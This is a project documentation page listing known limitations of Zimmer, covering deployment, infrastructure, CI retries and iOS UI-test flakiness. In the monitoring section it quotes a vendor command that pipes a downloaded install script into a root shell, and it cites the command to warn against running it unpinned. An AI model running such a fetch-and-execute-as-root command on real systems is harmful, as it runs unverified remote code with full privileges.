---
title: Known limitations
description: Every bug, quirk, brittle assumption, and open question found by reading the code. This page is meant to be read, not skipped.
sidebar:
  order: 1
---

This page aggregates every known bug, quirk, and brittle assumption in Zimmer, derived by reading the
code rather than the old docs, which were themselves often wrong.

Every item names a file so you can verify it. Nothing is left out for looking bad. Items whose first
line starts with 🔴 would bite a new operator immediately.

Nearly every item below links to the issue tracking it. The few that don't are deliberate — a
platform limit or a design choice we don't intend to change (Push notifications without the Push
API; `RAILS_MASTER_KEY` staying optional on staging, below) — and each says so in place.

---

## Deployment

The deploy is Kamal onto a persistent, Tailscale-only droplet: Terraform bootstraps the box (Docker,
Tailscale, Caddy, the deploy key), and Kamal owns the app stack — a `web` role and a `worker` role
running `bundle exec good_job start`, with durable named volumes for clones and credentials. The
items below are the sharp edges that survived that migration.

### `user_data` is frozen, so the deploy key and the Caddyfile can't be updated in place

The droplet carries `lifecycle { ignore_changes = [user_data] }` — that is what stops app changes from
force-replacing it. The cost: the Kamal deploy public key and the Caddyfile are delivered **only**
through `user_data`, so rotating `KAMAL_SSH_KEY` or changing `var.domain` produces **no plan diff** and
never reaches the box. Both require an explicit `terraform taint digitalocean_droplet.zimmer` — i.e.
deliberately re-creating the droplet, which is exactly the churn this model exists to avoid.

Rotating the deploy key is rare; changing the domain is rarer. But neither is a no-op.

Tracked in [#121](https://github.com/tadasant/zimmer/issues/121).

### A deployment that configures no git identity still cannot commit

`GitIdentityProvisioner` writes `user.name` / `user.email` into `~/.gitconfig` at boot from
`ZIMMER_GIT_USER_NAME` / `ZIMMER_GIT_USER_EMAIL` ([provisioning](/operate/provisioning/#the-git-identity-an-agent-session-commits-with)).
Set neither, or only one, and it writes nothing: a session in that deployment still meets
`Author identity unknown` on its first commit, exactly as it did before that class existed.

**No issue tracks this, deliberately** — it is a design choice, not a defect awaiting a fix.

That is the deliberate half of the fix, not an oversight. The alternative is a default identity baked
into the repo, which would put Zimmer's guess — `Zimmer Agent <zimmer@localhost>` — into a
self-hoster's git history, silently and irreversibly. A missing identity fails loudly at commit time
and the session can recover; a wrong one is in the history forever. So the failure mode is preserved
on purpose for a deployment that has not said who it is, and the boot log says so in one line naming
both variables.

### Terraform cannot give the DigitalOcean metrics agent to a droplet that already exists

`digitalocean_droplet.zimmer` sets `monitoring = var.monitoring`, which defaults to `true`, so a
droplet this module creates is meant to boot with DigitalOcean's metrics agent — CPU, memory, disk
and load history, and the only metrics DO's own resource alert policies can evaluate. It is free.

It is also **create-time only**. `monitoring` is `ForceNew` in the provider (the schema flag, in
every 2.x release including the `~> 2.43` pin; the Update function has no `monitoring` branch), and
DigitalOcean's API exposes no droplet action to enable it — the `droplet_action.type` enum runs
`enable_backups` through `snapshot` with nothing for monitoring, and `godo`, the client the provider
itself uses, has no method for it. So on a droplet that already exists, asking for the agent is a
*destroy and recreate*. Both environments apply with `-auto-approve`, and the production apply owns
the box every Zimmer session runs on. `monitoring` therefore sits in `ignore_changes` alongside
`user_data`, which suppresses that diff and the replacement with it.

**The production droplet predates `monitoring`, so it has no agent** until a deploy-time converge
step installs one. That step belongs in the private companion repository's production deploy, where
the production droplet is applied, and [#651](https://github.com/tadasant/zimmer/issues/651) tracks
it. Until it runs, this is a departure from the rule that
[ops actions ship with the deploy](/operate/deploying/#ops-actions-ship-with-the-deploy).
DigitalOcean's own remedy is `curl -sSL https://repos.insights.digitalocean.com/install.sh | sudo
bash` in a root shell, which a deploy nobody approves by hand must not run. The converge step must:

- **Guard on the unit.** When `do-agent` is installed, enabled and active, do nothing and touch no
  network. Install only when it is absent.
- **Fail loudly, but after the cutover.** A converge that does not end with the unit `active` turns
  the deploy run red, because a silent miss looks converged and reports nothing. It does not block
  the release: a metrics agent that will not stay up must never stop a deploy or a rollback.
- **Pin the content, not only the publisher.** Install one package checked against a pinned
  SHA-256 before apt sees it. A signing key pinned by fingerprint is not enough. It pins who may
  publish, not what gets installed, and the package's own `/etc/cron.daily/do-agent` job upgrades
  it as root from DigitalOcean's repository wherever that repository is configured. Never pipe an
  unpinned installer into root.
- **Use access the deploy already holds.** cloud-init authorizes the deploy key for `root`, and both
  deploys already run their other converge steps as `root` over SSH.

**Staging has no converge step, and needs none.** Its one long-lived droplet also predated
`monitoring`; `Teardown staging` destroyed it on an idle night, so no staging droplet in state
predates the attribute, and `Deploy staging` creates each new one through this module with
`staging.tfvars.example` leaving `monitoring` at its default. An install branch there would never
run, and a root install step that has never run does not belong in an auto-approved deploy.
`test/infra/droplet_monitoring_test.rb` fails the build if staging starts turning `monitoring` off.

Two things here have **never been runtime-verified**:

- **That a droplet this module creates comes up with the agent.** Every droplet the module managed
  when `monitoring` landed predated it, so the next droplet `Deploy staging` creates is the first
  one to show it. The Graphs tab for that droplet in DO's console is the check. If it shows no agent
  metrics, staging needs a converge step after all.
- **Whether an agent installed after creation makes the API list `monitoring` in the droplet's
  `features[]`**, which is where the provider reads the attribute back from. If it does, the next
  refresh records `monitoring = true` and state matches config. If it does not, a converged droplet
  stays `monitoring = false` in state for good. That is harmless under `ignore_changes`, but state is
  then not where to check whether a droplet has the agent. The first converge against production
  settles it.

`ignore_changes` also means Terraform will not turn the agent back off, or back on if someone
disables it — both cheaper than a replace. Adjacent, and different: `var.node_exporter_enabled` puts
a `node_exporter` in cloud-init for an external monitoring plane. That is a different agent feeding
a different consumer, and it inherits the same create-time-only limit,
[below](#node_exporter-is-opt-in-and-reaches-only-a-rebuilt-droplet).

The DO agent reports host metrics. App telemetry goes to the self-hosted OTLP stack — see
[Observability](/operate/observability/).

### The no-Tailscale mode is not exercised by this repo's own deploys

An empty `tailscale_auth_key` provisions a droplet with [no Tailscale and no inbound
rule](/operate/provisioning/#running-without-tailscale). Neither of this repo's deployments runs that
way. Staging and production both join a tailnet, and `deploy-staging.yml` assumes one. So the
mode's evidence is narrower than the tailnet mode's: a mock-provider `terraform test` of both modes
that was run by hand for the PR that added it (CI has no Terraform binary, so it is not in the repo),
the rendered cloud-config parsed in `test/infra/cloud_init_template_test.rb`, and
`scripts/domain-cert.sh`'s `CERT_HOST_IP` path in `test/scripts/domain_cert_dns_test.rb` against
stubbed `ssh` and `curl`. The first droplet that actually boots without Tailscale belongs to a
downstream consumer.

Two edges come with the mode, not with a bug. The deploy's per-job `22/tcp` rule lives on a firewall
Terraform manages, so a `terraform apply` while the rule is open removes it. Apply first, then open
the rule. A fresh droplet answers on `:22` before cloud-init has authorized the deploy key, so the
first deploy has to retry SSH and wait for `cloud-init status --wait`. And with no tailnet, the only
break-glass path is the DigitalOcean web console.
`node_exporter` is refused at plan time, because the only address it binds is the tailnet's.

### `node_exporter` is opt-in, and reaches only a rebuilt droplet

`var.node_exporter_enabled` (default `false`) makes cloud-init install a pinned Prometheus
`node_exporter` as a systemd unit, bound to the droplet's tailnet address on `:9100`. It is the host
telemetry a self-hosted monitoring plane can scrape, in the conventional `node_*` metric names, for a
deployment that wants more than DigitalOcean's console shows.

It is **create-time only**, for the same reason [the deploy key and the Caddyfile
are](#user_data-is-frozen-so-the-deploy-key-and-the-caddyfile-cant-be-updated-in-place): it rides
`user_data`, which is under `ignore_changes`. Set it to `true` against a running droplet and
`terraform plan` reports no change at all — no error, no warning, and no exporter. What applies it is a
droplet rebuild (`recreate_droplet: true` on the staging deploy, or `terraform taint
digitalocean_droplet.zimmer`), or installing the binary and the unit on the live box by hand over
Tailscale SSH — which on production is the access [no agent session
has](#an-agent-sessions-ssh-key-is-root-on-every-host-it-can-reach-and-no-session-is-scoped).

Three consequences worth stating. **The scraper has to be on the tailnet**: the bind is a single
100.x address, and the DigitalOcean firewall opens no public TCP, so there is no route to `:9100` from
anywhere else — by design, and it is why enabling this needs no firewall change. The version is
**pinned** in `cloud-init.yaml.tftpl` with its checksum, because node_exporter reshapes collectors
between minor releases and that moves metric cardinality under whatever is scraping it; bumping it
means editing both, and then rebuilding a droplet to deliver it.

And **`:9100` has no TLS and no authentication**, so *every* tailnet peer the ACLs let reach this node
can read host telemetry and the box's mount and interface topology from it — including, on the
production droplet, the agent sessions that run on it. That is the same trust boundary the app itself
sits behind, so it is a reasonable trade rather than a new hole; but the control is the
[Tailscale ACL](/operate/provisioning/#tailscale-acls), not this module, which adds no firewall rule
and no auth of its own.

**The install path has not been exercised on a real droplet.** Rendering it is verified — the template
is parsed as YAML both ways in CI, the pinned binary was downloaded, checksum-verified and run, and
the wrapper was executed to confirm it binds one interface address and nothing else. What has not
happened is a droplet boot with the flag on, because that needs a rebuild: on production, the box
every session runs on; on staging, one of [five weekly Let's Encrypt
issuances](#rebuilding-staging-costs-a-lets-encrypt-issuance-and-there-are-only-five-a-week). So the
first real exercise of this path is whenever a droplet is next rebuilt with it enabled, and that is
the moment to check `systemctl status node_exporter` rather than assume.

### The Cloudflare edge's connector has not registered against a real tunnel from this repo

The [optional Cloudflare edge](/operate/deploying/#optional-cloudflare-edge) is verified in pieces.
The header handling was checked through a real Cloudflare edge and cloudflared, using a throwaway quick
tunnel. The converge script was run against a real Docker daemon: the pinned image read its `0400`
token file as its nonroot uid and got as far as server-side registration, which a fake token cannot
pass. The domain pin was checked between a separate bridge network and a host-network Caddy. What has
not happened is a connector registering with a **real** tunnel token. Neither repo had a Cloudflare
account wired when this landed, so the first deploy that sets `CLOUDFLARE_TUNNEL_TOKEN` is the first
real exercise. The converge fails that deploy if no connection registers, so the failure is loud.

The domain pin reaches the web and worker containers, and no further. Containers that an agent
session starts through the worker's own Docker daemon (`.agent-containers/`) have their own
`/etc/hosts` and resolve the domain through public DNS. Behind the edge, a call from one of them to
`https://<domain>` meets Cloudflare Access.

Two smaller edges. The connector is delivered only by the deploy, so a droplet rebuilt from scratch has
no tunnel until its first deploy finishes. And with the edge on, the tunnel's traffic skips Caddy, so
Caddy-side changes (headers, logging) affect only tailnet traffic.

### RAILS_MASTER_KEY is optional on staging, and silently degrades when absent

Staging *can* read encrypted credentials: `config/credentials/staging.yml.enc` is committed, and
`deploy-staging.yml` passes the `STAGING_RAILS_MASTER_KEY` secret through `.kamal/secrets.staging` as
`RAILS_MASTER_KEY`. What remains sharp is what happens without it.

The key is not required, on purpose — failing the deploy would break staging for any fork or
self-hoster that has not set the secret. And it cannot fail loudly at runtime either: ActiveSupport
reads the key as `ENV["RAILS_MASTER_KEY"].presence` (`active_support/encrypted_file.rb`), so blank and
unset are the same thing, `secrets_loader.rb` rescues the miss, and there is no `require_master_key`.
The app boots, healthy, serving **no** `mcp_secrets` — Slack triggers go quiet, and any MCP server
with a `${VAR}` placeholder fails at session start. `deploy-staging.yml` emits a
`::warning::` when the secret is empty, which is the only signal you get.

Production is unaffected: its `.enc` is bind-mounted onto the droplet rather than committed, and
`PROD_RAILS_MASTER_KEY` is mandatory in practice.

Alerting is not part of the flip side: staging's monitors report through the obs pipeline, whose
staging half reaches no Slack channel at all — `SENTRY_DSN_BACKEND` points at the
`zimmer-backend-staging` GlitchTip project, which has no recipient, and the Grafana rule on Zimmer's
error logs subtracts staging from the environments it counts. What `staging.yml.enc` still holds is
the alert channel's **id**, which Zimmer reads only to recognize that channel, never to post to it.

### The release build's retry masks a flake

`release-image.yml` builds the app image up to three times before giving up, because an account-wide
GHCR secondary rate limit intermittently breaks both the `zimmer-base` pull on the way in and the
`zimmer` push on the way out (see
[Deploying](/operate/deploying/#the-release-build-retries-ghcr-on-the-way-in-and-on-the-way-out)).
That is the right trade for a registry hiccup, but it is still a **blind** retry: it does not read the
error, so it cannot tell a throttled push from a genuinely rejected one, and it buys its quiet by
making real breakage slower to surface — 330 seconds of backoff plus three builds before it goes red,
with `concurrency: release-image` queueing the next push behind all of it. (The builds themselves are
not as expensive as that sounds: every attempt runs on the same long-lived buildkit instance, so a
retry resumes from its local cache. A push-side retry re-does little more than the export; only an
early pull-side failure costs close to a full rebuild.)

Blindness is the deliberate half of that trade — the same throttle has already appeared as a 403 on a
base blob, a 404 on a base manifest, and a 403 on a push HEAD, so matching error strings would miss
the fourth shape. What it costs is precision: a build broken for an ordinary reason still burns the
full retry budget before going red. `.github/scripts/await-ghcr.sh` softens that by reading a manifest
from both the base and app packages between attempts and annotating which was refused — but the
annotation only *reports*, nothing acts on it, and because both probes are reads they cannot clear a
write-side throttle even when both come back green.

The blindness extends to two more of the registry steps in the job — three of the four points it
touches GHCR are retried, and `Build & push base image` is the one that is not. `Log in to GHCR` runs `.github/scripts/ghcr-login.sh` — the same `docker login` a
`docker/login-action` step would run, three times, backing off 90s then 240s — because a single-shot
login is a single point of failure in front of everything else: on 2026-09-02 one
`net/http: TLS handshake timeout` reaching `ghcr.io/token` failed the release 48 seconds in and
skipped every step after it. And `Resolve base image` retries its `imagetools inspect` three times,
5s then 15s apart, because that read fails *closed* into `need_base=true` — a hiccup there does not
fail the job, it escalates into a full base rebuild and push against a registry that may already be
refusing the account.

Neither retry is free of the same objection. The login now takes up to 5.5 minutes of backoff to
report a token that is genuinely wrong, and the base resolve pays 20 seconds of waiting on every
legitimate base bump, since a base declaration that really did change is absent and so exhausts the
retries every time. `Build & push base image` itself is still single-shot: a throttle that survives
the resolve's retries and then kills the base build fails the job before the app build's first
attempt is reached. That path has not been observed failing; all the real incidents were the app
build and the login.

### A PR can still merge a migration version `main` claimed after its last check

The duplicate-version checks re-ask every open PR when `main` gains a migration. A PR that would
collide gets its CI re-run, which turns it red, and loses `ready to merge` (see
[Deploying](/operate/deploying/#checking-a-pr-against-main-as-it-is-now)). They can't stop a merge
that ignores both, or one that lands in the minutes before the sweep's job gets a runner. Only *Require branches to be up to date before merging* or a merge queue
closes that, and neither is configured. If a collision gets through, the release build fails, and an image built some other way refuses to
boot. Either way the deploy fails instead of silently skipping a migration, and production stays on
the old image until someone renumbers the migration.

### A push from an older server opens nothing on a phone with several deployments

The iOS app opens a tapped push on the deployment that sent it, which it reads from the push's
`deployment` tag. A server from before that tag sends pushes without it. On a phone signed in to
one deployment, such a push opens as it always did. On a phone signed in to several, the app cannot
tell which one sent it, so it only comes to the front and opens no session: the same session id on
another deployment is another session. Updating the sending deployment fixes it.

The same happens when a deployment's base URL (`ZIMMER_PROD_BASE_URL`) is unset or names a host
other than the ones the phone signed in to: its tag matches none of the phone's deployments.

The phone registers its APNs token with a deployment when that deployment comes to the front. If
APNs gives the phone a new token, a deployment not opened since keeps the old one, and its pushes
stop until it is opened again.

A push also reaches the phone only from a deployment whose APNs key belongs to the team that signs
the app. Every deployment the app adds must be configured with such a key, or it sends nothing.

### Universal links have not opened the app on a real phone

The server half (`/.well-known/apple-app-site-association`) and the build half (the
`associated-domains` entitlement) are built and tested
([Universal links](/extend/ios-app/#deployments)), and both are off until a human ticks
Associated Domains on the App ID and sets `ZIMMER_IOS_UNIVERSAL_LINKS_ENABLED` and
`ZIMMER_IOS_APPLE_TEAM_ID`. Until then a plain `https://<zimmer>/sessions/<id>` link opens Safari.
No device has fetched the file through Apple's CDN yet, and no CI job can: the CDN fetches only
for a signed build on a phone. An edge such as Cloudflare Access that gates the whole host blocks
that fetch unless `/.well-known/apple-app-site-association` is let through. A build names its hosts
when it is signed, so links to a deployment missing from `ZIMMER_IOS_EXTRA_UNIVERSAL_LINK_HOSTS` open
the browser even when the app is signed in there. The **Open in app** bar still works for those.

When the app is handed a link it cannot open itself (its deployment is not on the phone, or is
signed out), it gives the URL back to iOS for the browser. Apple's documented behaviour is that an
app opening a link to its own associated domain goes to Safari, not back to the app, but that has
not been watched on a device either.

### An iOS deployment's app host can't be added after the fact

The iOS app matches a deployment by its server address alone. Adding a server that is already on the
phone switches to it, keeping the addresses it was added with. So a deployment added without an app
host, whose web origin later goes behind Cloudflare Access, keeps showing "It likely needs an app
host". The only way to give it one is to remove it and add it again with the App host filled in,
which drops its drafts and settings on the phone. A first add that is refused this way is never put
on the list, so trying again with the App host works.

### The Ask Zimmer shortcut has not run on a phone

The iOS app's *Ask Zimmer* App Intent (`ios/App/Zimmer/Intents/AskZimmerIntent.swift`) is compiled
by CI, and its start and every failure's sentence are `AskZimmer` in ZimmerKit, tested on Linux
against scripted refusals. It has not been run from Shortcuts, the Action Button or Siri on a device,
and no UI test can drive Shortcuts. Whether words kept from a run that iOS ends (`UnsentAsks`) are always
on disk by then is unobserved too. How Shortcuts passes an empty text variable, whether Siri
matches "Ask Zimmer" ahead of its own handling, and the unlock prompt it requires on a locked phone
are unobserved.

### A phone used only from the car must be opened once a month

The iOS app's Cloudflare Access credential for the app host lasts as long as the Access application's
session, which each deployment sets: 30 days on the maintainer's, 24 hours by Cloudflare's default.
Renewing it needs the sign-in sheet, which only the phone's own screen can show. The app asks to renew
a 30-day one when a week or less is left, at launch and whenever Zimmer comes to the front on the
phone. A phone that never shows Zimmer's screen for the last week of those 30 days lets it lapse, and from then on the car cannot reach Zimmer at all: every request is
refused at the edge, before Rails or its logs see it, and the call log the app would send about it is
refused too. The app schedules a notification for an hour into that last week to say so, which helps only if
notifications are allowed for Zimmer, and only for the deployment in front on the phone. The phone
asks to renew early once each time Zimmer comes to the front, so a sheet closed unfinished is asked
for again on the next visit. Once the credential has lapsed there is no such limit: closing the sheet
lets the next refused request open it again. The car says *Sign in on your phone* rather than retrying, and
opening Zimmer on the phone renews it. The *Ask Zimmer* shortcut is refused the same way, and says to
open the app and sign in.

With a shorter session the phone has to be opened that much more often: about once a day for a 24-hour
one, which is renewed in its last six hours and has no notification. Set the app host's Access session to
30 days if the car is to be used without the phone.

**Renewing early can gain nothing, and then the car is cut off at the expiry.** Cloudflare documents
Access issuing a new credential when the old one expires. On a real phone, against a deployment with
30-day sessions, signing in to the edge again left the expiry in Settings where it was (one observation).
When that happens the app stops asking until the expiry, so the credential does lapse, and the car is
refused from then until Zimmer is next opened on the phone. Opening Zimmer during the last week does not
prevent it. The notification then comes a minute
after the expiry to say so. Ending the Access session first might force a new credential; that is
untested, and could bring back the Google login.

A lapsed credential is the inferred cause of the CarPlay Live Mode outage of 2026-11-26: no request from that attempt
reached production, and two code reads found nothing in the Live changes of the days before that could
stop a call. It is inferred, not observed, because nothing outside the phone records an edge refusal of
the app host. Cloudflare's Access logs would, and they are not readable from this repository.

### An iOS build older than the backlog reads a backlogged session as on the board

The iOS app decodes a board-visibility value it does not know as `visible`. A build installed before
`backlogged` existed therefore draws a backlogged session as an ordinary row when its list updates
locally, and offers *Snooze* rather than *Put back on the board*. The server still filters the On
board list, so a fresh load is right. Updating the app fixes it; nothing on the server can.

### A long press or an account-test drag in the iOS UI tests absorbs one accessibility timeout

Before XCUITest presses anything, it asks SpringBoard which applications are focused, to check
for a system alert in the way. On a loaded CI simulator that one call has hung for its full
60-second IPC timeout and come back `kAXErrorIPCTimeout`. Nothing got pressed, and the app was idle
with the row on screen
([run 41371175993](https://github.com/tadasant/zimmer/actions/runs/41371175993), session-page shard).
`pressForMenu` in `ios/App/ZimmerUITests/RowLongPress.swift` records the first such timeout in a
call as an expected failure and presses again, and so do `pressForMenuInPlace` beside it and the
drag in `AccountUITests`. XCTest also throws after a failed action, which with the failure expected
would end the test there and pass it, so the press is made in Objective-C
(`InterruptionCatch.m`), which catches that, and the rest of the test runs. The hang itself has not been
forced on demand: what is tested is a press that fails another way. A
second timeout in the same call, or any other error, still fails the test. XCTest can give up on the
call first, at 65 seconds, and then the message is `Timed out while fetching attributes`
([run 51056430832](https://github.com/tadasant/zimmer/actions/runs/51056430832), photos shard), so both
messages count. Every other XCUITest action runs the same
check unprotected, so the same hang anywhere else in the suite still fails its test, and a failure
reading "Failed to get list of active applications" means a re-run, not a code change.

### A picture an iOS UI test never got does not fail the test

A UI test keeps pictures of the screens it reaches, as evidence. No assertion reads them. In
[run 51692622116](https://github.com/tadasant/zimmer/actions/runs/51692622116) (operations shard) the
simulator did not answer one request for a picture within XCTest's 30 seconds, with the app drawn, idle
and showing what the test had just asserted, and the test failed on it. `attachScreenshot` in
`ios/App/ZimmerUITests/Screenshots.swift` asks once more, and if that times out too it attaches a note
in the picture's place and the test goes on. Two unanswered requests take a minute, so a test must not take
a picture while something it still needs is about to time out, such as a toast. The assertions after the
picture still run: `InterruptionCatch.m` catches what XCTest throws, as for a press above.

A green run can therefore be missing a picture: look for an attachment ending "(no picture)". Any other
failure while taking one still fails the test, and so does a simulator that stays stuck, at the next
query, unless the picture was the test's last step. Why the simulator stalled is not known.
`test/config/ios_ui_test_screenshots_test.rb` fails on a UI test that takes a picture any other way.
The photographs of key screens in the `photos` shard are taken by `simctl` and do not go through this.

### An iOS UI test waits for an app whose launch was slow to be acknowledged

XCTest asks `xcodebuild`, on the Mac, to launch the app, and fails the test if the request is not
acknowledged in 60 seconds: `Timed out while launching application via Xcode.` `xcodebuild` acknowledges
it before it installs or starts the app, so nothing the app does can cause that failure. In
[run 51761694426, attempt 1](https://github.com/tadasant/zimmer/actions/runs/51761694426/attempts/1) (the CarPlay
drill) the acknowledgement took 60.8 seconds, and `xcodebuild` launched the app 17 seconds after XCTest had
given up. In the green runs of the same week it took a few seconds at most as a rule, and 25 at worst. Why it was
slow is not known: the Mac's load average was 390 on three cores, and `xcodebuild` had just failed to
look up its debugger's version, which it does on every launch, with or without a debugger in the scheme.

So every UI test launches the app through `launchApp` in `ios/App/ZimmerUITests/Launch.swift`. After that one
failure it gives the app 90 seconds to arrive, and fails the test if it does not. Any other failure to launch
fails the test. An app that crashes or hangs as it starts still fails, at the test's next look at it. A test
that met this shows an expected failure in its result. The wait has been forced by freezing `xcodebuild` for
75 seconds at a launch, and the CarPlay drill ran to its end after one.

`xcodebuild` can be as slow to end the app the previous test left running, which XCTest does first. After 60
seconds the test fails with `Failed to terminate com.tadasant.zimmer`, and nothing is launched. In
[run 52385517317, attempt 1](https://github.com/tadasant/zimmer/actions/runs/52385517317/attempts/1) (the board
shard) `xcodebuild` took the request on 57 seconds late and the old app ended at once, but XCTest heard of it 12
seconds after it had given up. The recording shows the home screen until the test failed. After that failure
`launchApp` launches the app once more, after up to 60 seconds for the old one to go if XCTest still counts it as
running. An old app that XCTest still sees after that fails the test, and so does a second failure to end it. A
slow launch after it is treated as above. The wait has been forced by freezing `xcodebuild` for 62, 75 and 200
seconds as the app was launched again: `app.launch()` failed the test, and `launchApp` did not. After a
freeze, a failed assertion, a crash and a hang in the new app each still failed it.

`test/config/ios_ui_test_launches_test.rb` fails on a UI test that launches or ends the app any other way.

### The iOS UI tests run on an overloaded Mac, and waiting does not help

GitHub's `macos-26` runner has three cores, and a booted simulator keeps it overloaded for the whole
run. In [run 51070202068](https://github.com/tadasant/zimmer/actions/runs/51070202068) the one-minute
load average was over 300 just after the boot. Left alone for five minutes it was still 118, it rose past
300 again once the tests started, and it never fell below 62. So `ios/bin/ui-test` does not wait for a
quiet simulator. It prints the load and the busiest processes before and after the tests.

A tap can be lost on such a Mac. In run 51056430832 the first test's tap on Settings was sent and never
opened the sheet. That the load is why is inferred: that run recorded no load. `openSettingsFromMore`
taps Settings again, at most twice, when no sheet has opened, and keeps the app's hierarchy each time.
A tap lost anywhere without a retry of its own still fails its test.

### One failed iOS UI job on `main` is re-run before anyone is paged

The simulator can stop answering for up to a minute on that Mac, mostly just after it boots. The app is
fine, but whatever the test was doing then fails: a launch, a tap, a screenshot, ending the last app. In
[run 52748540952](https://github.com/tadasant/zimmer/actions/runs/52748540952) it was the launch of the
first test after the boot. XCTest gave up with "Timed out while acquiring background assertion", while
the app was up and every later step of the same test worked. From 22 to 30 December 2026, leaving out the
broken `xcode-27` image, every failure on `main` was in one of the first three tests after a boot.

The likely cause is that everything in the simulator reads iOS's files through one Mac process,
`diskimagesiod`, whose reads macOS slows down as background work. A sample taken during one stall showed
the app and the home screen both waiting on it. Turning that slowdown off made the reads fast, and the
CarPlay drill then failed more often, so it stays on. A longer settle and a higher priority for the process
did not help either. A bigger, paid runner is untested.

So `alert-ci-failure.yml` re-runs a lone failed job of `ios-ui-tests.yml` once, on another Mac, and pages
only if it fails again ([CI failure alerts](/operate/deploying/#ci-failure-alerts)). That has a cost:

- A real failure in one job pages later, by however long the job takes to run again.
- A real bug that shows only some of the time can pass the re-run and never page. The run's first
  attempt keeps its failure and artifacts, and a run on `main` whose attempt is above 1 is where to look.
  A job that failed with an app crash is never excused this way: it pages at once.
- If a newer push has already started its own run, there is no re-run: the newer run answers. It pages
  if the same job failed there too, even if that run's own re-run then passed.
- It is not a guarantee. Two stalls in a row still page, as the CarPlay drill's did in
  [run 52700937248](https://github.com/tadasant/zimmer/actions/runs/52700937248).

A pull request's iOS jobs are not re-run: `gh run rerun <id> --failed`.

### Two rows in the iOS UI tests are tapped again if their page does not open

A tap XCUITest reports as delivered can do nothing. On
[run 41912420047](https://github.com/tadasant/zimmer/actions/runs/41912420047) (operations shard), it
landed on a hittable point on a trigger's row, the app went idle at once, and 30 seconds later the
same row was still on the same list. Nothing in the run says where the tap went, so the cause is not
known, and nothing rules out the app dropping it. `tapToOpen` in
`ios/App/ZimmerUITests/OperationsUITests.swift` taps again after 5 seconds, three tries at most, for
a trigger's row and an inbox notification. It helps only if the tap never reached the row's action:
if the action ran and the page still did not open, a second tap changes nothing and the test fails.
Most other taps in the suite have one try, so the same loss there still fails its test, and a page
that never appeared behind a tap that succeeded means a re-run first.

### Merge's confirmation in the iOS UI tests is tapped again if it stays up

A tap on a confirmation dialog's button can be lost too. On
[run 44930302886](https://github.com/tadasant/zimmer/actions/runs/44930302886) (photos shard),
XCUITest found the app's "Authorize the merge?" dialog, synthesised the tap on Merge #1261, and the
dialog was still on screen 20 seconds later with nothing in the toast log, so the button's action
never ran. Why the tap was lost is not known. `confirmInDialog` in
`ios/App/ZimmerUITests/ConfirmationDialog.swift` taps again after 5 seconds, three taps at most,
and only while the button is still there, so a dialog that took the tap is not tapped twice. Each
retry keeps the app's hierarchy as an attachment, on green runs too. Only `DecisionsUITests` uses it. Every other confirmation in the suite has one tap, so the
same loss there still fails its test, and a dialog still up behind a tap that succeeded means a
re-run first.

### A link's long press in the iOS UI tests presses again if no menu comes

A long press XCUITest reports as delivered can bring nothing. On
[run 43330313836](https://github.com/tadasant/zimmer/actions/runs/43330313836) (session-page shard),
the status summary's paragraph was on screen with the app idle, the 1.5-second press was
synthesised on it, and the run's recording shows no change at all from the press to the end of the
20-second wait: no lift, no menu. The test took 82 seconds against 29 on a green run, so the runner
was loaded. Why the press was lost is not known. `pressForMenuInPlace` in
`ios/App/ZimmerUITests/RowLongPress.swift` presses again after 5 seconds, three presses at most, and
the link-menu tests in `TranscriptParityUITests` and `InAppLinksUITests` use it. Other long presses that open a menu in
place still have one try, so the same loss there still fails its test, and a menu that never came
behind a press that succeeded means a re-run first.

### The iOS fixture holds a Health action's cooldown for fifteen minutes, not thirty seconds

The server refuses a second cleanup, retry or trash within 30 seconds (`HealthActionCooldown`), and
the iOS fixture quotes the API's refusal word for word. It does not enforce the same window. On
[run 47758280816](https://github.com/tadasant/zimmer/actions/runs/47758280816) (operations shard,
attempt 2), the app went a minute without idling after `test_a_cooldown_refusal_is_shown_in_place`
tapped Trash a second time, and the second confirmation landed 165 seconds after the first. By
then the 30-second window had expired, the fixture ran the trash again, and the test failed without
seeing the refusal. So `FakeZimmerAPI.fixtureCooldownSeconds` holds the refusal for 15 minutes.
A fixture test cannot see the cooldown expire and the action run again, and no test tries to.

### A wait in the iOS UI tests slows the app it waits on

`waitForExistence` queries the app's accessibility tree again and again until it finds its element,
and the app's own timers run late while a query is answered. On a loaded runner one query can take
seconds. On [run 45092022457](https://github.com/tadasant/zimmer/actions/runs/45092022457) (board
shard), queries in `test_a_flap_lands_once_for_the_last_disconnect` averaged 2.3 seconds, against
0.7 to 1.3 on most runs, and the phone landed on the call about two seconds after the 20-second wait
ran out. So in `LiveHandoverUITests`, the tests that wait out a car script with the app in front and
nothing to do in it leave it alone until the landing is due (`letTheScriptPlay`), and only then look. The script also times every move from
launch, so one late move does not push back the rest. Other tests that wait on an app timer still
query throughout, so a timeout there with slow queries in the log can mean the app was late only
because it was being asked.

### Some waits in the iOS UI tests can be decided by a slow query

When a wait's clock runs out, XCTest cancels an accessibility query that is still being answered.
Usually the wait then fails, having seen nothing: on
[run 45603621053](https://github.com/tadasant/zimmer/actions/runs/45603621053) the keyboard had been
gone for three seconds when the wait began, and its one query was cancelled 19 seconds in. Sometimes
the cancelled query's answer, "not there", gets in first, and a wait for something to go passes with
the thing still on screen: on
[run 45623496827](https://github.com/tadasant/zimmer/actions/runs/45623496827) a wait completed 20.3
seconds into its 20 with the keyboard held up. The waits in `ios/App/ZimmerUITests/Waits.swift`
believe only an answer that came inside the clock, and look once more after it ends, outside the
waiter, where the query has XCTest's own, longer limit. Every shared helper that waits on a predicate
uses them.

Seventeen of the UI test files still have waits of their own, and can fail, or pass, the same way. They
are listed in `test/config/ios_ui_test_waits_test.rb`, which fails on a new one. They move a few at a
time because a pull request runs every UI test class it touches, and all of them together take the
`ios_smoke` job over an hour.

`BoardStaysCurrentUITests` waits with no late look, because there the clock is part of what is tested:
it gives a row five seconds to go, to tell a read on return from the fifteen-second poll, and a late
look could see the poll's. A query slower than that fails it.

### Dragging the iOS trigger form back up can stall

In the iOS trigger form, a drag toward the top of the form can move the whole sheet instead of the list, with the rows above still out of reach. On [run 42138907862](https://github.com/tadasant/zimmer/actions/runs/42138907862), 115 climbs from the prompt to the top on the simulator took a median of 9 drags and as many as 21, where about 8 is what the distance needs, and one used 30, with the list stalled for over a minute before it moved on. Why is not known: the runs were not instrumented to read the list's scroll position, and nothing was measured on a real device. It may not need a refusal at all, since only that climb was measured.

A refusal does not depend on it, because the form scrolls to the refusal itself. Somebody scrolling a long form by hand can still meet it, and so can the other upward `reveal`s in `TriggerEditorUITests`, which are short and have not failed this way. A failed save that is not a refusal, such as a network error, still shows its banner at the top of the form with no scroll, so it can appear off screen.

### A menu item's identifier can be missing on iOS 27

